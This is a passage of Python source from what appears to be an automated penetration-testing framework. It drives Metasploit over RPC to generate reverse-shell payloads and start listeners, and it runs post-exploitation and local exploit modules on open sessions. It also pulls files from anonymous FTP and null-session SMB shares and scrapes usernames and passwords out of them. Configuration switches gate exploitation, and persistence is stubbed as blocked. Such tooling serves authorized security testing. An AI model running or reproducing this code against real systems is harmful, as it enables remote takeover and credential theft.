                  argv=["-p", payload, f"LHOST={lhost}", f"LPORT={lport}", "-f", "raw", "-o", str(payload_file)],
                  targets=[host], timeout=ctx.app.config.offensive.timeouts.get("reverse_shell", 120))
    gen_result = ctx.run(gen, out_dir=out)
    if not gen_result.succeeded:
        return gen_result
    client = ctx.msfrpc
    if client is None:
        return ToolOutcome(status="failed", summary="msfrpcd is not available",
                           error="no Metasploit RPC client", limitations=["no handler started"])
    output = client.run_console(["use exploit/multi/handler", f"set PAYLOAD {payload}",
                                 f"set LHOST {lhost}", f"set LPORT {lport}", "run -j"], max_wait=60)
    value = {"host": host, "payload": payload, "lhost": lhost, "lport": lport,
             "payload_file": payload_file.name, "output": _clip(output, 2000)}
    outcome = ToolOutcome(status="ok", summary=f"reverse-shell handler started on {lhost}:{lport} ({payload})",
                          exit_code=0, duration_s=0.0,
                          facts=[IntentFact("reverse_shell.listener", value, "reverse_shell")],
                          assets=[AssetCandidate("listener", f"listener:{lhost}:{lport}", value, sensitive=True)],
                          artifacts={"payload": payload, "lhost": lhost, "lport": lport,
                                     "payload_file": payload_file.name})
    outcome.sensitive = True
    return outcome


def post_session(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_post_exploitation:
        return ToolOutcome(status="failed", summary="post-exploitation is disabled by configuration",
                           error="offensive.allow_post_exploitation is false", limitations=["no post module ran"])
    module = intent.payload.get("module")
    session = intent.payload.get("session")
    host = _bare_host(intent.target)
    client = ctx.msfrpc
    if client is None:
        return ToolOutcome(status="failed", summary="msfrpcd is not available",
                           error="no Metasploit RPC client", limitations=["no post module ran"])
    output = client.run_console([f"use {module}", f"set SESSION {session}", "run"], max_wait=300)
    value = {"module": module, "session": session, "host": host, "output": _clip(output, 8000)}
    outcome = ToolOutcome(status="ok", summary=f"{module} on session {session} completed",
                          exit_code=0, duration_s=0.0,
                          facts=[IntentFact("post.module", value, "post_session")],
                          artifacts={"module": module, "session": session})
    outcome.sensitive = True
    return outcome


def local_exploit(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    if not ctx.app.config.offensive.allow_exploitation:
        return ToolOutcome(status="failed", summary="exploitation is disabled by configuration",
                           error="offensive.allow_exploitation is false", limitations=["no exploit ran"])
    module = intent.payload.get("module")
    session = intent.payload.get("session")
    lhost = intent.payload.get("lhost")
    lport = intent.payload.get("lport")
    host = _bare_host(intent.target)
    client = ctx.msfrpc
    if client is None:
        return ToolOutcome(status="failed", summary="msfrpcd is not available",
                           error="no Metasploit RPC client", limitations=["no exploit ran"])
    output = client.run_console([f"use {module}", f"set SESSION {session}",
                                 f"set LHOST {lhost}", f"set LPORT {lport}", "run"], max_wait=300)
    value = {"module": module, "session": session, "host": host, "output": _clip(output, 8000)}
    outcome = ToolOutcome(status="ok", summary=f"{module} on session {session} completed",
                          exit_code=0, duration_s=0.0,
                          facts=[IntentFact("local.exploit", value, "local_exploit")],
                          artifacts={"module": module, "session": session})
    outcome.sensitive = True
    return outcome


def _persistence(intent: Intent, ctx: ToolContext) -> ToolOutcome:
    return ToolOutcome(status="failed", summary="persistence is not implemented and is never run",
                       error="persistence is blocked by policy", limitations=["no persistence mechanism exists"])


# -- helpers -----------------------------------------------------------------
def _cookie(ctx: ToolContext, host: str | None) -> str | None:
    cookies = getattr(ctx, "session_cookies", {}) or {}
    if not cookies or not host:
        return None
    if host in cookies:
        return cookies[host]
    for h, c in cookies.items():
        if h and h in host:
            return c
    return None


def _bare_host(value: str) -> str:
    if value.startswith("["):
        end = value.find("]")
        return value[1:end] if end >= 0 else value
    if value.count(":") == 1:
        host, port = value.rsplit(":", 1)
        if port.isdigit():
            return host
    return value


def _port_of(target: str) -> int | None:
    if target.startswith("["):
        end = target.find("]")
        rest = target[end + 1:] if end >= 0 else ""
        port = rest[1:] if rest.startswith(":") else ""
        return int(port) if port.isdigit() else None
    if target.count(":") == 1:
        _, port = target.rsplit(":", 1)
        if port.isdigit():
            return int(port)
    return None


_CRED_RE = re.compile(
    r"(?i)(?:username|user|login|account)\s*[:=]\s*([^\s,;]{1,64})\s+"
    r"(?:password|passwd|pass)\s*[:=]\s*([^\s,;]{1,128})"
)


def _harvest_credentials(text: str) -> list[dict]:
    found: list[dict] = []
    seen: set[tuple[str, str]] = set()
    for m in _CRED_RE.finditer(text):
        username, password = m.group(1), m.group(2)
        if username.lower() in ("username", "user", "login", "account"):
            continue
        if (username, password) in seen:
            continue
        seen.add((username, password))
        found.append({"username": username, "password": password})
    return found


def _hydra_password(text: str) -> str | None:
    for line in text.splitlines():
        if "login:" in line and "password:" in line:
            m = re.search(r"password:\s*(\S+)", line)
            if m:
                return m.group(1)
    return None


def _safe_name(name: str) -> str:
    """Reduce a target-controlled filename/share-name to a safe basename inside the artifact dir."""
    base = name.replace("\\", "/").rstrip("/").split("/")[-1]
    if base in ("", ".", ".."):
        return "_"
    return base


def _ftp_harvest(ctx: ToolContext, host: str, out: Path, entries: list[str]) -> list[dict]:
    dl = out / "downloads"
    dl.mkdir(parents=True, exist_ok=True)
    creds: list[dict] = []
    seen: set[tuple[str, str]] = set()
    for name in entries[:50]:
        path = dl / _safe_name(name)
        r = ctx.run(Command(label="ftp_download", tool="curl",
                            argv=["-s", "--connect-timeout", "10", "--max-time", "30",
                                  "--user", "anonymous:anonymous", "-o", str(path),
                                  f"ftp://{host}/{name}"],
                            targets=[_bare_host(host)], timeout=90), out_dir=out)
        if not r.succeeded:
            continue
        for cred in _harvest_credentials(ctx.read_text(path, 512_000)):
            if (cred["username"], cred["password"]) in seen:
                continue
            seen.add((cred["username"], cred["password"]))
            creds.append(cred)
    return creds


def _smb_harvest(ctx: ToolContext, host: str, out: Path, shares: list[dict]) -> list[dict]:
    creds: list[dict] = []
    seen: set[tuple[str, str]] = set()
    for share in shares[:10]:
        name = share["name"]
        dl = out / "shares" / _safe_name(name)
        dl.mkdir(parents=True, exist_ok=True)
        r = ctx.run(Command(label="smb_download", tool="smbclient",
                            argv=["-N", f"//{host}/{name}", "-c",
                                  "prompt OFF; mget *.txt *.cfg *.conf *.ini *.bak *.log *.md *.yml *.yaml 2>/dev/null"],
                            targets=[host], timeout=120), out_dir=dl)
        if not r.succeeded:
            continue
        for path in dl.iterdir():
            if not path.is_file():
                continue
            for cred in _harvest_credentials(ctx.read_text(path, 512_000)):
                if (cred["username"], cred["password"]) in seen:
                    continue
                seen.add((cred["username"], cred["password"]))
                creds.append(cred)
    return creds


def _ftp_entries(text: str) -> list[str]:
    return [ln.split()[-1] for ln in text.splitlines() if ln.strip()]


def _smb_shares(text: str) -> list[dict]:
    shares = []
    for line in text.splitlines():
        if "|" not in line:
            continue
        parts = line.split("|")
        if len(parts) < 2 or parts[0] in ("Sharename", "---------"):
            continue
        name, typ = parts[0].strip(), parts[1].strip()
        if name == "IPC$" or name.endswith("$"):
            continue
        shares.append({"name": name, "type": typ})
    return shares


def _wordlists(ctx: ToolContext) -> list[Path]:
    """Return the content-discovery wordlists to try, in escalating order.

    Parrot OS default locations (/usr/share/wordlists and SecLists) are tried first, from the
    small dirb list up to the large raft lists; the bundled list is only a fallback for machines
    without them. The caller tries them in order and stops on the first that hits.
    """
    configured = ctx.app.config.offensive.wordlist
    if configured:
        return [Path(configured).expanduser()]
    candidates = [
        Path("/usr/share/wordlists/dirb/common.txt"),
        Path("/usr/share/seclists/Discovery/Web-Content/common.txt"),
        Path("/usr/share/seclists/Discovery/Web-Content/raft-small-words.txt"),
        Path("/usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt"),
        paths.SHIPPED_CONFIG_DIR / "wordlists" / "common.txt",
    ]
    out: list[Path] = []
    seen: set[str] = set()
    for path in candidates:
        if path.is_file() and str(path) not in seen:
            seen.add(str(path))
            out.append(path)
    return out


def _int(value) -> int | None:
    try:
        return int(str(value).strip())
    except (TypeError, ValueError):
        return None


def _header(text: str, name: str) -> str | None:
    for line in text.splitlines():
        key, sep, value = line.partition(":")
        if sep and key.strip().lower() == name:
            return value.strip()
    return None


_FORM_RE = re.compile(r"(?is)<form\b[^>]*>(.*?)</form>")
_ACTION_RE = re.compile(r"(?is)\baction\s*=\s*[\"']?([^\"'\s>]+)")
_METHOD_RE = re.compile(r"(?is)\bmethod\s*=\s*[\"']?([a-z]+)")
_INPUT_RE = re.compile(r"(?is)<(?:input|select|textarea|button)\b[^>]*\bname\s*=\s*[\"']([^\"']+)[\"']")
_FILE_INPUT_RE = re.compile(r"(?is)<input\b[^>]*\btype\s*=\s*[\"']file[\"'][^>]*>")
_LINK_RE = re.compile(r"(?is)<a\b[^>]*\bhref\s*=\s*[\"']([^\"']+)[\"']")


def _extract_forms(body: str, base_url: str) -> list[dict]:
    forms = []
    for m in _FORM_RE.finditer(body):
        block = m.group(0)
        action = _ACTION_RE.search(block)
        method = _METHOD_RE.search(block)
        fields = [{"name": fm.group(1)} for fm in _INPUT_RE.finditer(block)]
        file_fields = []
        for fm in _FILE_INPUT_RE.finditer(block):
            nm = re.search(r"(?is)\bname\s*=\s*[\"']([^\"']+)[\"']", fm.group(0))
            if nm:
                file_fields.append(nm.group(1))
        action_url = urljoin(base_url, action.group(1).strip()) if action else base_url
        forms.append({"url": action_url, "method": (method.group(1) if method else "get").upper(),
                      "fields": fields, "file_fields": file_fields})
    return forms


def _extract_links(body: str, base_url: str) -> list[str]:
    links = []
    for m in _LINK_RE.finditer(body):
        href = html.unescape(m.group(1)).strip()
        if not href or href.lower().startswith(("#", "javascript:", "mailto:", "tel:", "data:")):
            continue
        links.append(urljoin(base_url, href))
    return links


def _title(text: str) -> str | None:
    m = re.search(r"(?is)<title[^>]*>(.*?)</title>", text)
    if not m:
        return None
    title = re.sub(r"\s+", " ", html.unescape(re.sub(r"<[^>]+>", "", m.group(1)))).strip()
    return title[:300] or None


def _first_cve(value) -> str | None:
    if not value:
        return None
    if isinstance(value, list):
        value = ",".join(str(v) for v in value)
    m = re.search(r"CVE-\d{4}-\d{4,}", str(value), re.I)
    return m.group(0).upper() if m else None


def _clip(text: str, limit: int) -> str:
    text = re.sub(r"\x1b\[[0-9;]*m", "", text)
    return text[-limit:] if len(text) > limit else text
